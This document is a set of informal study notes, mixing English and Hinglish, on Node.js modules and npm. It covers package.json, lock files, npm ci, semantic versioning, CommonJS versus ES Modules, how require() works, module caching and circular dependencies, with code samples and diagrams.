 ```js 
 // math.js
function add(a, b) {
  return a + b;
}

module.exports = add;

// use: in other file 
// app.js
const add = require("./math");

console.log(add(10, 20));

//  third-party
const express = require("express");
 ```


# node_modules
node_modules: A directory created by npm/yarn/pnpm that stores the third-party packages and their dependencies installed for a Node.js project.

"node_modules is the folder where npm installs a project's third-party packages and all their nested dependencies. package.json lists the packages we need with version ranges, and package-lock.json records the exact versions of the whole tree, so anyone can recreate the same node_modules with npm install, or npm ci in CI. That's why node_modules goes in .gitignore: it's huge, reproducible, and can contain OS-specific compiled code. When we require a bare name like express, Node first checks built-in modules, then looks in ./node_modules, and walks up parent directories until it finds the package, then loads the file named by its main or exports field. Modern npm flattens the tree to avoid duplicates and only nests a package when versions conflict. CLI tools live in node_modules/.bin and run through npm scripts or npx."

my-app/
│
├── node_modules/
│   ├── express/
│   ├── body-parser/
│   ├── ...
│
├── package.json
└── package-lock.json

```js
Node.js Modules
│
├── 1. Core / Built-in Modules
│      ├── fs
│      ├── http
│      ├── path
│      └── events
│
├── 2. Local / Custom Modules
│      └── ./math.js
│
└── 3. Third-party Modules (node_modules)
       ├── express
       ├── mongoose
       └── jsonwebtoken
```

# 📦 What is npm?


npm (Node Package Manager) is the tool and the online registry that let you install, share and manage JavaScript packages (reusable code written by other people).

"npm is the Node Package Manager. It's three things: the public registry of JavaScript packages, the command-line tool that installs and manages them, and the npmjs.com website. A project's package.json describes the project and lists its dependencies, split into dependencies for production and devDependencies for development, plus scripts we run with npm run. Versions follow semantic versioning, MAJOR.MINOR.PATCH. A caret allows minor and patch updates and a tilde allows only patches, so package-lock.json records the exact resolved versions to make installs reproducible, and in CI we use npm ci. Packages install locally into node_modules, global installs are for CLI tools, and npx runs a package's command without installing it. Because packages are third-party code, I use npm audit and check packages before adding them. Yarn, pnpm and Bun are alternatives that use the same registry."
```js
npm install express

This installs Express and its dependencies into:

Part	What it is
The registry	A huge online database of packages (over 3 million) at registry.npmjs.org. It's the largest software registry in the world.
The CLI	The npm command in your terminal: npm install, npm run, npm publish
The website	npmjs.com, where you search packages, read docs and check download counts



npm install                 # install everything listed in package.json
npm install express         # add a package to dependencies
npm install -D jest         # add to devDependencies
npm install -g nodemon      # install globally (a CLI tool for the whole machine)
npm uninstall express       # remove a package
npm update                  # update within the allowed version ranges
npm outdated                # show which packages have newer versions
npm ci                      # clean, exact install from package-lock.json (for CI and production)
npm list --depth=0          # show installed top-level packages
npm audit                   # check for known security vulnerabilities
npm audit fix               # fix them where it's safe




Local (default)	vs Global (-g)
Goes into the project's node_modules	///  global Goes into a system-wide folder
Listed in package.json	Not listed in any project
For libraries your code requires	For CLI tools you run anywhere
✅ Preferred: every project pins its own versions	Use sparingly; prefer npx



npm scripts

scripts are shortcuts for commands, and they can use tools in node_modules/.bin without installing them globally:

"scripts": {
  "start": "node app.js",
  "dev": "nodemon app.js",
  "test": "jest --coverage",
  "lint": "eslint .",
  "build": "tsc",
  "prestart": "npm run build"
}
npm start
npm run dev
npm start and npm test work without run. Every other script needs npm run <name>.
pre and post hooks: prestart runs automatically before start, and posttest after test.


Why package-lock.json exists: ^4.19.2 is a range. Without a lock file, two developers installing a week apart could get different versions. The lock file records the exact version of every package in the tree, so everyone, CI and production get identical installs. Always commit it.

6. npx: run without installing

npx runs a package's command directly, downloading it temporarily if needed:

npx create-vite@latest my-react-app
npx eslint .

Useful for one-time project generators and for running local tools without global installs.


```
node_modules/

npm also uses:  (package.json)   to store project information, dependencies, and scripts.

# What is npx?
npx is a tool for executing package binaries/CLI commands without necessarily installing them globally.
```js
npx create-vite@latest my-app   // runs the CLI without a global install
npx nodemon server.js            // runs the locally installed nodemon from node_modules/.bin
```

# What is package.json?
package.json .(what needs?) contains project metadata, scripts, and dependency declarations.

```js
{
  "name": "my-app",
  "version": "1.0.0",
  "description": "",
  "main": "server.js",
  "scripts": {
    "start": "node server.js"
  },
   "keywords": [],
  "author": "",
  "license": "ISC",
  "dependencies": {
    "express": "^5.1.0"
  }
}
```

# What is package-lock.json?
(what exactly installed)
package-lock.json records the exact dependency tree and versions used for reproducible installations. 


"package-lock.json is an auto-generated file that records the exact version, download URL and integrity hash of every package in the dependency tree, including transitive dependencies, and where each one sits in node_modules. package.json usually uses version ranges like ^4.19.2, so without a lock file, installs done at different times could get different versions and cause 'works on my machine' bugs. The lock file makes installs reproducible across developers, CI and production. Its SHA-512 integrity hashes also protect against tampered packages, because npm refuses to install if the hash doesn't match. It should always be committed and never edited by hand. npm install can update it, while npm ci installs strictly from it, fails if it doesn't match package.json, and never changes it, which is why we use npm ci in CI and Docker builds."


**npm init**
npm init -y initializes a Node.js project by creating a package.json file with default values without prompting the user for input.
npm init → ask questions ❓
npm init -y → automatically sets default Values  ✅

npm i express is  dependency installation command
npm init -y ko project initialization command

```js
                             Node.js Project
                                       │
             ┌────────────┼────────────┐
             │                        │                        │
             ▼                        ▼                        ▼
       package.json         package-lock        node_modules
             │                        │                        │
             │                        │                        │
        Dependency            Exact               Actual
        declaration           versions            packages
             │                        │                        │
             └────────────┼────────────┘
                                        ▲
                                        │
                                      npm
                                        │
                            install / update / manage
                                        │
                                       npx
                                        │
                                    execute CLI




package-lock.json ek auto-generated file hai jo record karti hai ki aapke project mein har package (aur uske har dependency) ka EXACT version kaunsa install hua, kahan se download hua, aur uska security hash kya hai.

Kaam: jo bhi, jab bhi, jahan bhi npm install kare (aap, teammate, CI ya production server), use bilkul same node_modules mile.

package.json      → "mujhe express 4.x chahiye"     (range, flexible)
package-lock.json → "express 4.19.2 install hua tha" (exact, fixed) 🔒



1. Yeh problem solve kaise karta hai? (asli wajah)

package.json mein aksar range hoti hai:

"dependencies": { "express": "^4.19.2" }

^ ka matlab: 4.x.x mein jo bhi latest ho, chalega.

❌ Bina lock file ke, kya hota hai:
1 Jan  : Aapne install kiya       → express 4.19.2  ✅ app chal rahi hai
15 Jan : express 4.20.0 release hua (galti se ek bug ke saath)
20 Jan : Teammate ne install kiya → express 4.20.0  ❌ uske paas app crash
         Aap : "Mere machine pe to chal raha hai!" 🤷
1 Feb  : Production deploy        → 4.20.0          💥 production down

Aur yeh sirf express ki baat nahi. Express ke andar ~60 packages hain, sabki apni ranges. Unme se koi bhi ek chupchaap update ho sakta hai. Inhe transitive dependencies kehte hain, aur aapko pata bhi nahi chalta.

✅ Lock file ke saath:
1 Jan  : Aapne install kiya → express 4.19.2 → lock file mein likha gaya 🔒
20 Jan : Teammate ne install kiya → lock file padhi → express 4.19.2 ✅
1 Feb  : Production → lock file padhi → express 4.19.2 ✅

Sabke paas exact same versions, poore tree ke. "Works on my machine" khatam.


{
  "name": "my-app",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "requires": true,
  "packages": {
    "": {
      "name": "my-app",
      "dependencies": { "express": "^4.19.2" }
    },
    "node_modules/express": {
      "version": "4.19.2",
      "resolved": "https://registry.npmjs.org/express/-/express-4.19.2.tgz",
      "integrity": "sha512-5T6nhjsT+EOMzuck8JjBHARTHfMht0POzlA60WV2pMD3gyXw2LZnZ+ueGdNxG+0calOJcWKbpFcuzLZ91YWq9Q==",
      "dependencies": {
        "body-parser": "1.20.2",
        "debug": "2.6.9"
      }
    },
    "node_modules/debug": {
      "version": "2.6.9",
      "resolved": "https://registry.npmjs.org/debug/-/debug-2.6.9.tgz",
      "integrity": "sha512-..."
    }
  }
}


"node_modules/express"	Package node_modules mein kahan rakha jaayega (structure bhi lock hota hai)
version	Exact version jo install hua
resolved	Kahan se download hua (exact URL)
integrity	File ka SHA-512 hash: security check 🔐
dependencies	Is package ko kya chahiye
dev: true	Sirf devDependency hai
lockfileVersion	File ka format version (npm 7+ mein 2 ya 3)
integrity: security ka hero 🔐

Download ke baad npm file ka hash nikaalta hai aur lock file wale hash se match karta hai:

Lock file hash : sha512-5T6nhj...
Download hash  : sha512-5T6nhj...  ✅ same → install
Download hash  : sha512-XYZ999...  ❌ alag → EINTEGRITY error, install band

Agar kisi ne beech mein file badal di ho (hacked mirror, ya registry pe chhed-chhaad), to npm pakad lega.



Lock file kab banti aur kab badalti hai?

Yeh automatically hota hai. Kabhi haath se edit mat karo.

Command	Lock file pe asar
npm install (pehli baar)	✅ Banti hai
npm install express	✅ Express aur uske deps jodta hai
npm uninstall express	✅ Hata deta hai
npm update	✅ Range ke andar naye versions pe update
npm install (lock already hai)	Lock ke hisaab se install. Lock tabhi badlega jab package.json aur lock match na karein
npm ci	❌ Kabhi nahi badalti





. npm install vs npm ci 
	npm install	npm ci
Lock file use karta hai?	✅ Haan, lekin zarurat pade to update bhi kar deta hai	✅ Sirf lock file follow karta hai
Lock file badal sakta hai?	✅ Haan	❌ Kabhi nahi
package.json aur lock match na karein?	Lock update kar deta hai	❌ Error deke ruk jaata hai
Purana node_modules?	Upar se update karta hai	Pehle delete, phir fresh install
Speed	Normal	Aksar fast
Kab use karein	Development, package jodte waqt	CI/CD, Docker, production


# Dockerfile
COPY package.json package-lock.json ./
RUN npm ci --omit=dev
5. Git mein daalna hai? ✅ HAAN, hamesha
✅ package.json        → commit
✅ package-lock.json   → commit   (iske bina lock ka koi fayda nahi)
❌ node_modules/       → .gitignore
Merge conflict aaye (do logon ne alag packages jode):

git checkout --theirs package-lock.json
npm install
Pehle package.json ka conflict haath se theek karo, phir upar ke commands chalao. npm lock file ko dobara sahi bana dega. Lock file ka conflict haath se kabhi mat sulajhao.

Ek exception: agar aap library bana rahe ho jo npm pe publish hogi, to aapki lock file users ke project mein use nahi hoti (publish bhi nahi hoti). Users ke paas unki apni lock file hoti hai. Phir bhi apne CI ke liye commit karna achha hai.



package.json (aap likhte ho):

{
  "dependencies": {
    "express": "^4.19.2"
  }
}

👉 "Express 4.19.2 ya usse naya 4.x chalega." Yeh ek range hai.

package-lock.json (npm likhta hai):

"node_modules/express": {
  "version": "4.19.2",
  "resolved": "https://registry.npmjs.org/express/-/express-4.19.2.tgz",
  "integrity": "sha512-5T6nhj...",
  "dependencies": { "body-parser": "1.20.2", "debug": "2.6.9" }
},
"node_modules/debug": { "version": "2.6.9", ... },
"node_modules/body-parser": { "version": "1.20.2", ... }

👉 "Exactly 4.19.2 install hua, yahan se download hua, yeh hash tha, aur iske andar ke har package ka exact version yeh hai."


"package.json is the project manifest that we write. It holds the project's metadata and scripts and lists only the direct dependencies, usually as version ranges like ^4.19.2. package-lock.json is generated by npm. It records the exact version, download URL and integrity hash of every package in the full dependency tree, including transitive dependencies. package.json says what's acceptable, the lock file says exactly what was installed. Both should be committed: the manifest defines the requirements, and the lock file makes every install identical and verifiable."

```



# What is npm ci command?
npm ci is a clean and reproducible dependency installation command that installs the exact dependency versions specified in package-lock.json and is commonly used in CI/CD environments.

"npm ci is a clean install meant for automated environments. It requires a package-lock.json, checks that it matches package.json and fails if they're out of sync, deletes any existing node_modules, then installs exactly the versions in the lock file, verifying each integrity hash. Unlike npm install, it never modifies package.json or the lock file and can't add individual packages. That makes builds reproducible: CI, Docker images and production get exactly the dependency tree the team reviewed and committed. It's also often faster because it skips dependency resolution. I use npm install when changing dependencies locally and npm ci in pipelines, usually with --omit=dev for production images."


npm ci
```js
npm ci (clean install) installs dependencies exactly as recorded in package-lock.json. It starts from a clean slate and never changes the lock file. It's designed for automated environments like CI pipelines, Docker builds and production deploys, where installs must be identical and predictable every time.

npm ci

. What it does, step by step
1. Check that package-lock.json exists        → if not: ❌ error, stop
2. Check the lock file matches package.json   → if not: ❌ error, stop
3. Delete the existing node_modules folder    → always starts fresh
4. Install every package at the EXACT version in the lock file
5. Verify each download against its integrity hash (SHA-512)
6. Never write to package.json or package-lock.json

It doesn't resolve versions or look at ranges like ^4.19.2. The lock file has already decided everything, and npm ci just follows it.


Changing dependencies? → npm install
Reproducing dependencies? → npm ci


. Why it matters: the "it passed CI but broke in production" problem
With npm install in CI:
  Lock file says debug@4.3.4
  but package.json changed, or the lock is stale
  → npm install quietly resolves debug@4.3.5 and updates the lock
  → CI tests run on a version nobody reviewed ❌

With npm ci in CI:
  Lock file and package.json don't match
  → npm ci fails immediately with a clear error ✅
  → a developer fixes it locally and commits the correct lock file

npm ci makes problems loud and early instead of silent.

The error looks like this:

npm ERR! `npm ci` can only install packages when your package.json and
npm ERR! package-lock.json are in sync. Please update your lock file
npm ERR! with `npm install` before continuing.

Fix: run npm install locally, check the changes, and commit the updated package-lock.json.


. Useful flags
npm ci --omit=dev

Skips devDependencies (jest, eslint, nodemon), for a smaller and safer production install.

npm ci --ignore-scripts

Skips packages' install scripts (preinstall, postinstall). Useful for security, but some packages with native code (like bcrypt or sharp) need those scripts to build.
```

# What is npm scripts ?
npm scripts are custom commands defined in the scripts field of package.json to automate common development tasks such as starting, testing, building, and linting an application.
```js
{
  "scripts": {
    "start": "node server.js",
    "dev": "nodemon server.js",
    "test": "jest",
    "build": "tsc"
  }
}
// Run:
npm start
npm run dev
npm test
npm run build
```

# What is Semantic Versioning?
Semantic Versioning (SemVer) is a versioning convention that uses MAJOR.MINOR.PATCH, where MAJOR indicates breaking changes, MINOR indicates backward-compatible features, and PATCH indicates backward-compatible bug fixes.

"Semantic versioning is a convention where a version is MAJOR.MINOR.PATCH. PATCH is for backward-compatible bug fixes, MINOR for backward-compatible new features, and MAJOR for breaking changes, and the lower numbers reset to zero when a higher one increases. In package.json, a caret like ^4.19.2 accepts minor and patch updates below 5.0.0, a tilde like ~4.19.2 accepts only patches below 4.20.0, and a plain version pins it exactly. For 0.x versions the caret is stricter: ^0.2.3 only allows 0.2.x, because before 1.0.0 any change can be breaking. Pre-release tags like 2.0.0-beta.1 sort before the final release and aren't picked up by normal ranges. Since SemVer is only a promise, we still rely on the lock file and tests to keep installs safe."

```js
SemVer version number likhne ka ek rule hai: MAJOR.MINOR.PATCH. Is number ko dekh ke hi pata chal jaata hai ki naya version safe hai ya aapka code tod dega.

        4 . 19 . 2
        │    │    └── PATCH : bug fix               → bina soche update karo ✅
        │    └─────── MINOR : naya feature, purana sab chalega → safe ✅
        └──────────── MAJOR : breaking change        → code toot sakta hai ⚠️

Kyun zaroori: npm pe lakhon packages hain. Agar har package apni marzi se version number badhaye, to aap kabhi nahi jaan paoge ki update safe hai ya nahi. SemVer ek promise hai jo package author users se karta hai.
```

# What is Caret (^) Vs Tilde (~)
^ allows compatible minor and patch updates within the same major version, while ~ generally allows only patch updates within the same minor version.
```js
"express": "^5.1.0" //Minor + patch updates allowed, but major version  will  same 

    ^5.1.0
    │ │ │
    │ │ └── patch
    │ └──── minor
    └────── major
Allowed:
            5.1.0 ✅
            5.1.1 ✅
            5.2.0 ✅
            5.9.9 ✅
            5.x.x ✅
Not allowed:
                6.0.0 ❌


suppose today installed:   "express": "^5.1.0"

After 3 Months:  Express 5.4.0  is available
npm update / fresh resolution ke context mein npm compatible newer 5.x version ko choose kar sakta hai.

Why?
Because:

5.1.0 → 5.4.0

minor update hai aur major version 5 same hai.


~ :
"express": "~5.1.0"
~5.1.0
  │ │ │
  │ │ └── patch (can change)
  │ └──── minor fixed
  └────── major fixed

Only patch updates allowed; minor version  same .
Allowed:
            5.1.0 ✅
            5.1.1 ✅
            5.1.2 ✅
            5.1.9 ✅
Not allowed:
            5.2.0 ❌
            5.3.0 ❌
            6.0.0 ❌

"express": "*"
* Wildcard  -Any version can satisfy

"express": ">=5.1.0"
5.1.0 ya usse newer version allowed
                                    5.1.0 ✅
                                    5.2.0 ✅
                                    6.0.0 ✅
                                    7.0.0 ✅

"express": ">5.1.0"   
5.1.0 se greater version.
                    5.1.0 ❌
                    5.1.1 ✅
                    5.2.0 ✅
                    6.0.0 ✅

// ⚠️ Special case: for 0.x versions ^ is stricter
"^0.2.3"  → allows 0.2.x only (>=0.2.3 <0.3.0), because in 0.x the minor is treated as breaking
"^0.0.3"  → allows exactly 0.0.3
```

# What is  Dependencies vs devDependencies?
Dependencies are packages required by the application at runtime (production), while devDependencies are packages used during development, testing, linting, or building and are generally not required at runtime in production.
npm install -D ==   npm install --save-dev
```js
{
  "dependencies": {
    "express": "^5.1.0",
    "mongoose": "^8.0.0",
    "jsonwebtoken": "^9.0.0"
  },
  "devDependencies": {
    "nodemon": "^3.0.0",  //🛠️ Development tool
    "eslint": "^9.0.0"  //🛠️ Code quality tool
  }
}
```


# What is CommonJS ?
CommonJS (CJS) is a synchronous module system traditionally used by Node.js to organize and reuse JavaScript code, where modules are imported using require() and exported using module.exports.




```js
CommonJS (CJS) is a module system for JavaScript. It's the original way Node.js splits code into files, using require() to import and module.exports to export.

// math.js: export
function add(a, b) { return a + b; }
module.exports = { add };

// app.js: import
const { add } = require('./math');
console.log(add(2, 3)); // 5
1. Why it exists


In 2009, JavaScript had no built-in module system. Browsers loaded scripts with <script> tags, and everything shared one global scope, which caused name clashes and messy dependencies.

To use JavaScript on servers, developers needed a way to split code into files with private scope and explicit imports. The CommonJS project defined a standard for that, and Node.js adopted it from the start. Official ES Modules (import/export) only arrived in 2015, and Node supported them properly around 2019–2020. That's why most older Node code and much of npm is CommonJS.



All five come from the module wrapper function Node puts around every CommonJS file:

(function (exports, require, module, __filename, __dirname) {
  // your file's code
});

That wrapper is why each file has private scope, why those names work without importing, why top-level this is module.exports, and why a top-level return is allowed.



How CommonJS behaves
a) Synchronous loading
require() reads and runs the file immediately, and the next line waits for it.

console.log('before');
const math = require('./math');   // math.js runs completely, right here
console.log('after');
That’s fine on a server, where files are on the local disk. It’s a poor fit for browsers, where every file would be a network request, which is one reason ES Modules were designed differently.

b) Dynamic: require is a normal function call
You can call it anywhere, conditionally, with a computed path:

if (process.env.NODE_ENV === 'development') {
  const morgan = require('morgan');      // loaded only in development
  app.use(morgan('dev'));
}

const lang = 'hi';
const messages = require(`./locales/${lang}.json`);  // JSON loads directly too
The flip side is that tools can’t fully know the dependencies before running the code, so bundlers can’t reliably remove unused code (tree-shaking).

c) Cached: each module runs once
The first require runs the file and stores the result in require.cache. Every later require of the same file returns the same object, which is why a db.js module acts as a singleton.

const a = require('./counter');
const b = require('./counter');
console.log(a === b); // true
d) Exports are values, not live bindings (interview point 🏆)
require gives you whatever module.exports held at that moment. If you copy a primitive out, it won’t update later:

// counter.js
let count = 0;
module.exports = { count, inc: () => { count++; } };

// app.js
const counter = require('./counter');
counter.inc();
console.log(counter.count); // 0 ❌ (a copy taken when the object was built)
In ES Modules, imports are live bindings: an exported let count that changes is seen updated by importers.

// counter.mjs
export let count = 0;
export const inc = () => { count++; };

// app.mjs
import { count, inc } from './counter.mjs';
inc();
console.log(count); // 1 ✅ (live binding)
e) Resolution order
require('fs');          // 1. built-in module (highest priority)
require('./utils');     // 2. relative path: tries ./utils.js, .json, .node, ./utils/index.js
require('express');     // 3. bare name: searches node_modules, walking up parent folders



"CommonJS is the module system Node.js originally adopted, before JavaScript had official modules. Each file is a module: we import with require() and export by assigning to module.exports, with exports as a shortcut. Node wraps each file in a function that provides require, module, exports, __filename and __dirname, which also gives every file private scope. require is synchronous and dynamic: it runs the module immediately, can be called conditionally, and caches the result, so each module runs once and behaves like a singleton. Exports are plain values copied at require time, unlike ES Modules, which are static, support tree-shaking and top-level await, and use live bindings. Node treats .cjs files, and .js files without "type": "module", as CommonJS. ES Modules are the standard for new code, but CommonJS is still very common across npm and existing Node projects."
```


```js
// math.js
const add = (a,b)=>a+b

const subtract = (a, b) => a - b;

module.exports=add; //   assigning add function to the whole  module.exports
// or (these are ALTERNATIVES — in a real file use only one style, the last assignment wins)

module.exports.add = add; // module.exports is an object and we are adding add property  like this 👇
module.exports ={
    add:add
}

// multiple files /module 

module.exports={add,subtract} //object export

// app.js
const add = require("./math.js"); // works when math.js did: module.exports = add
console.log(add(20,30))//50

//multiple import /
const math = require("./math");
// or also we can do like this :
const { add, subtract } = require("./math");//by destructuring object    because  require() gets object 
// like :
{
  add: add,
  subtract: subtract
}

console.log(math.add(10, 20));
console.log(math.subtract(20, 10));

```
# What is ES Modules ?
ES Modules are the standardized JavaScript module system introduced in ECMAScript 2015 (ES6), using import and export to share code between modules.


ES Modules (ESM) are the official, built-in module system of JavaScript, part of the ECMAScript standard since ES2015 (ES6). They use import and export, and work in both browsers and Node.js.

. Why ES Modules were created

Before 2015 the language had no modules, so the community built its own: CommonJS for Node and AMD for browsers. They were incompatible, and CommonJS's synchronous require didn't suit browsers, where every file is a network request.

ES Modules gave JavaScript one standard module system that:

works everywhere (browsers, Node, Deno, Bun),
is static, so tools can analyse imports before running code,
can load files asynchronously, which browsers need.


**Named Export:** An ES Module export that exports a value with a specific name, which is normally imported using the same name inside {}.
**Default Export:** An ES Module export that defines the module’s primary/default value, which can be imported without {} and with any local name.

```js
// math.js
export const add = (a,b)=>a+b // named export
const subtract = (a, b) => a - b; 

export default subtract;  // default export 

// app.js
import {add} from "./math.js"; // named import 
import subtract from "./math.js"  // default import 
console.log(subtract(20,10)) // 10
console.log(add(20,30))//50

// Note: to use import/export in Node.js, set "type": "module" in package.json or use the .mjs extension.

Key features
a) Live bindings

An import is a live, read-only view of the exported variable, not a copy:

// counter.js
export let count = 0;
export function inc() { count++; }

// app.js
import { count, inc } from './counter.js';
console.log(count); // 0
inc();
console.log(count); // 1 ✅ updated automatically (CommonJS would still show 0)

count = 5;          // ❌ TypeError: Assignment to constant variable (imports are read-only)
b) Tree-shaking

Since imports are static, bundlers like Vite, Rollup and webpack can drop unused exports:

import { debounce } from 'lodash-es';   // only debounce ends up in the bundle

That's why front-end libraries ship ESM builds.

c) Dynamic import() for lazy loading

When you do need a conditional or computed import, use the import() function. It returns a Promise:

if (user.isAdmin) {
  const { renderAdminPanel } = await import('./admin.js');   // loaded only when needed
  renderAdminPanel();
}

const lang = 'hi';
const messages = await import(`./locales/${lang}.js`);

React's lazy(() => import('./Page')) code-splitting is built on this.

d) Top-level await
// db.js
import { MongoClient } from 'mongodb';
const client = await MongoClient.connect(process.env.MONGO_URL);
export const db = client.db('shop');

Any module importing db.js waits until the connection is ready.

e) Always strict mode, and top-level this is undefined
x = 10;            // ❌ ReferenceError (no accidental globals)
console.log(this); // undefined
f) import.meta: information about the current module
import.meta.url        // 'file:///C:/project/app.js'
import.meta.dirname    // replaces __dirname (Node 20.11+)
import.meta.filename   // replaces __filename

require, module, exports, __dirname and __filename don't exist in ESM, because there's no CommonJS wrapper function.

g) JSON imports
import config from './config.json' with { type: 'json' };
h) Each module runs once (cached)

Like CommonJS, a module is evaluated once and shared, so singletons work the same way.

7. In the browser
<script type="module" src="/app.js"></script>
Module scripts are deferred by default: they run after the HTML is parsed.
They have their own scope, not the global one.
Import paths must be full URLs or relative paths (./utils.js), unless you use an import map.




"ES Modules are JavaScript's official module system, introduced in ES2015, using import and export. A file can have many named exports and one default export. Unlike CommonJS, ESM is static: loading happens in three phases, construction, linking and evaluation, so the whole dependency graph is parsed and connected before any code runs. That enables early errors, parallel loading and tree-shaking. Imports are live, read-only bindings rather than copied values. ESM always runs in strict mode, top-level this is undefined, it supports top-level await, and it uses import.meta instead of __dirname. For conditional or lazy loading there's dynamic import(), which returns a Promise. In Node we enable it with "type": "module" or .mjs files, and file extensions are required in import paths. It works natively in browsers and Node, so it's the standard for new code."
```

# How require()  works ?
require() is a CommonJS function in Node.js that loads another module and returns the value exported by that module through module.exports.

```js
require() finds the file, checks the cache, and if it's not cached, wraps the file in a function, runs it once, caches the result, and returns module.exports.

"require() works in five steps. First it resolves the request to an absolute filename: built-in modules win first, relative paths try the exact name, then .js, .json and .node extensions and index files, and bare names are searched in node_modules folders walking up the directory tree, using the package's exports or main field. Second, it checks require.cache and returns the cached module.exports if the module was already loaded. Otherwise it creates a new Module object and caches it before running anything. It then loads the file by extension: JSON is parsed, .node addons are loaded natively, and JavaScript is wrapped in a function that receives exports, require, module, __filename and __dirname, compiled by V8, and called with this set to module.exports. Finally it marks the module as loaded and returns module.exports. Caching before execution is what lets circular dependencies work, though the second module only sees a partially filled exports. The whole process is synchronous."

const math = require('./math');

That single line goes through five steps:

require('./math')
      │
      ▼
① RESOLVE    Turn './math' into a full path: C:\project\math.js
      │
      ▼
② CACHE?     Is that path in require.cache? ── yes ──► return cached module.exports
      │ no
      ▼
③ LOAD       Create a Module object, put it in the cache, read the file
      │
      ▼
④ WRAP+RUN   Wrap the code in a function and execute it once
      │
      ▼
⑤ RETURN     Mark it loaded and return module.exports



Step ②: Check the cache

Node looks up the resolved path in require.cache:

require.cache['C:\\project\\math.js']   // undefined → continue loading
                                        // Module object → return its exports now

If it's there, require returns the cached module.exports immediately, without running the file again. That's why every module behaves like a singleton.

Step ③: Create the module and cache it first
const module = new Module(filename, parent);
// module = { id, filename, exports: {}, loaded: false, children: [], paths: [...] }

require.cache[filename] = module;     // ⚠️ cached BEFORE the code runs

Putting the module in the cache before executing it is what stops circular dependencies from looping forever (see the circular dependency section below).


Step ④: Wrap and execute

For a .js file, Node wraps the source text in a function:

(function (exports, require, module, __filename, __dirname) {
  // ...contents of math.js...
});

compiles it with V8, then calls it:

compiledWrapper.call(
  module.exports,  // becomes top-level `this`
  module.exports,  // exports
  childRequire,    // a require() whose relative paths start from THIS file's folder
  module,          // module
  filename,        // __filename
  dirname          // __dirname
);

Now the file's code runs top to bottom. Whatever it assigns to module.exports (or adds to exports) is what the caller will receive.

Note that the require passed in is specific to this file: require('./x') inside math.js resolves relative to math.js's folder, not the caller's.

Step ⑤: Mark loaded and return
module.loaded = true;
return module.exports;

The caller gets module.exports, not the wrapper's return value. A top-level return 42 is ignored.
```

Steps inside require():
1. **Resolve** — find the absolute path (core module → relative/absolute file → node_modules lookup, trying .js, .json, .node, index.js).
2. **Check cache** — if `require.cache[path]` exists, return its `module.exports` immediately.
3. **Load** — read the file.
4. **Wrap** — wrap the code in a function: `(function (exports, require, module, __filename, __dirname) { ... })` — that's why these variables exist in every CommonJS file.
5. **Execute** — run the wrapped function synchronously.
6. **Cache + return** — store the module in the cache and return `module.exports`.

# What is module.exports ?
module.exports is a CommonJS object/property in Node.js used to define the value that a module makes available to other files through require().

# exports vs module.exports?
**module.exports:** The actual value/object that a CommonJS module exports and that require() returns.
**exports:** A reference/shortcut to module.exports, mainly used to add properties to the exported object.
module.exports → actual export
exports             → shortcut/reference
```js
// ✅ works — adds a property to the same object
exports.add = (a, b) => a + b;

// ❌ does NOT export anything — it only re-points the local `exports` variable
exports = { add };

// ✅ correct way to export a whole new object/function
module.exports = { add };
```
require() always returns module.exports, never the local `exports` variable.



# What is Node.js module caching?
Node.js module caching is a CommonJS mechanism where a module is executed only once when it is first required. Node.js stores its exported value in the module cache, and subsequent require() calls return the cached export instead of executing the module again.

Express, Mongoose, and custom CommonJS modules are cached by Node.js after their first require() within a process, so subsequent require() calls return the cached exports instead of re-executing the module.
Why it matters:

Faster repeated imports
Single shared instance across the app (singleton-like behavior)

```js
// counter.js
console.log("Module loaded");
let count = 0;
module.exports = () => ++count;

// or 

let count = 0;

module.exports = () => {
  count++;
  return count;
};

// The module is initialized only once, so count is shared through the cached module.

// app.js
const next = require("./counter.js");
// console.log(require.cache)
console.log(next())//1   (++count runs before returning)
console.log(next())//2
console.log(next())//3
// "Module loaded" is printed only ONCE, even if counter.js is required in many files

// require.cache is keyed by the module's absolute path:
const path = require.resolve("./counter.js");
console.log(require.cache[path]); // the cached Module object

// manually  Cache   clear  
// delete require.cache[path];
// require.cache

// Module caching ka scope process ke andar hota hai.
// if Node.js process restart
                                        Before restart:
                                        Cache exists
                                            ↓
                                        Process restart
                                            ↓
                                        Memory cleared
                                            ↓
                                        Cache gone

// Next process mein module fresh load hoga.
```
```js
require("./counter")
       ↓
First time?
       ↓ YES
Execute module
       ↓
Store in cache
       ↓
Return exports


require("./counter")
       ↓
Already cached?
       ↓ YES
Return cached exports
```

```js
const express = require("express");
const mongoose = require("mongoose");

// Node.js first time: 

require("express")/("mongoose")
      ↓
Node.js finds express package
      ↓
Express module execute
      ↓
module.exports
      ↓
require.cache  store
      ↓
express object return

// Multiple file  require()
// server.js
const express = require("express");

// userController.js
const express = require("express");

// authController.js
const express = require("express");

// Toh Express har file mein completely dobara initialize nahi hota.

                        require("express")
                                  │
                                  ▼
                        First time load
                                  │
                                  ▼
                        Execute Express
                                  │
                                  ▼
                        Module Cache
                                  │
              ┌─────────┼─────────┐
              ▼                  ▼                  ▼
            server          controller      auth
              │                  │                  │
              └─────────┼─────────┘
                                  ▼
                      Cached Express
```

***require("express")** loads the Express CommonJS module and returns its exported factory function. Calling express() invokes that factory and creates an Express application object, which we store in app and use for routes, middleware, and starting the server.


# What is 🔄 Circular Dependency
A circular dependency occurs when modules directly or indirectly depend on each other, forming a dependency cycle such as A → B → A.

In CommonJS, Node.js does not crash — it returns the **partially filled** `module.exports` of the module that is still loading, which can give `undefined` values.
```js

Jab do (ya zyada) modules ek doosre ko require karein, aur ek gol chakkar ban jaaye: A → B → A. Isi ko circular dependency kehte hain.

   a.js ──require──► b.js
     ▲                 │
     └────require──────┘        A ko B chahiye, B ko A chahiye 🔄

Bade chakkar bhi ho sakte hain: user.js → order.js → payment.js → user.js


// a.js
exports.loaded = false;
const b = require("./b");
console.log("in a, b.loaded =", b.loaded);
exports.loaded = true;

// b.js
const a = require("./a");          // a.js is not finished yet!
console.log("in b, a.loaded =", a.loaded); // false (partial export)
exports.loaded = true;

// node a.js
// in b, a.loaded = false
// in a, b.loaded = true





Node crash kyun nahi hota? (cache first)
require wale topic mein dekha tha: Node module ko chalane se PEHLE cache mein daal deta hai. Isliye infinite loop nahi banta. Lekin doosre module ko adha-bana (partial) exports milta hai.

// a.js
console.log('a: start');
exports.done = false;
const b = require('./b');            // ⏸️ a yahin ruka, b load hone gaya
console.log('a: b.done =', b.done);
exports.done = true;
console.log('a: end');
// b.js
console.log('b: start');
const a = require('./a');            // a cache mein HAI, lekin ADHA chala hai
console.log('b: a.done =', a.done);  // false 😮
exports.done = true;
